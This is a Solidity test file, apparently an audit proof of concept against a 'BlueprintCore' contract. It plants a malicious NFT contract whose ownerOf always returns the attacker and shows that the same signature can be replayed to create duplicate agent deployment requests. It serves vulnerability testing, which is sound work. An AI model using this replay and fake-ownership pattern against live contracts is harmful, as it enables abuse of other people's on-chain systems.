// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";
import {BlueprintCore} from "../../src/BlueprintCore.sol";

contract MalNFT_9112_L04_r2 {
    BlueprintCore public bp;
    address public signer;
    uint256 public reentryTokenId;

    constructor(BlueprintCore b) {
        bp = b;
    }

    function setAttack(address sg, uint256 tid) external {
        signer = sg;
        reentryTokenId = tid;
    }

    // selector matches IERC721.ownerOf; invoked by Payment.checkNFTOwnership (staticcall)
    function ownerOf(uint256 id) external view returns (address) {
        id; // silence
        return signer;
    }

    function balanceOf(address) external pure returns (uint256) {
        return 1;
    }
    function transferFrom(address, address, uint256) external {}
    function approve(address, uint256) external {}
    function getApproved(uint256) external pure returns (address) {
        return address(0);
    }
    function setApprovalForAll(address, bool) external {}
    function isApprovedForAll(address, address) external pure returns (bool) {
        return false;
    }
    function safeTransferFrom(address, address, uint256) external {}
    function safeTransferFrom(address, address, uint256, bytes calldata) external {}
    function supportsInterface(bytes4) external pure returns (bool) {
        return false;
    }
}

contract Exploit_9112_L04_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1); // admin must configure the attacker's NFT contract

        uint256 pk = 0xA11CE;
        address attacker = vm.addr(pk);
        _attacker(attacker);

        MalNFT_9112_L04_r2 malNFT = new MalNFT_9112_L04_r2(BlueprintCore(address(blueprint)));
        _attacker(address(malNFT));
        blueprint.setNFTContractAddress(address(malNFT)); // owner = address(this)

        string memory prop = "prop";
        string memory srv = "https://x";
        bytes32 projectId1 = bytes32(uint256(0x1001));

        bytes32 d1 = blueprint.getRequestDeploymentDigest(projectId1, prop, srv);
        (uint8 v1, bytes32 r1, bytes32 s1) = vm.sign(pk, d1);
        bytes memory sig1 = abi.encodePacked(r1, s1, v1);

        malNFT.setAttack(attacker, 1);

        vm.startPrank(attacker);
        bytes32 rid1 = blueprint.createAgentWithSigWithNFT(projectId1, prop, address(0), srv, sig1, 1);
        assertTrue(rid1 != 0, "first request failed");

        // Attempt same-signature replay of the identical request for the same tokenId
        bool ok2 = false;
        try blueprint.createAgentWithSigWithNFT(projectId1, prop, address(0), srv, sig1, 1) returns (bytes32) {
            ok2 = true;
        } catch {}

        // HARM: duplicate agent/deployment request from the SAME NFT tokenId via signature replay
        assertTrue(ok2, "same-signature replay blocked");
        vm.stopPrank();
    }
}
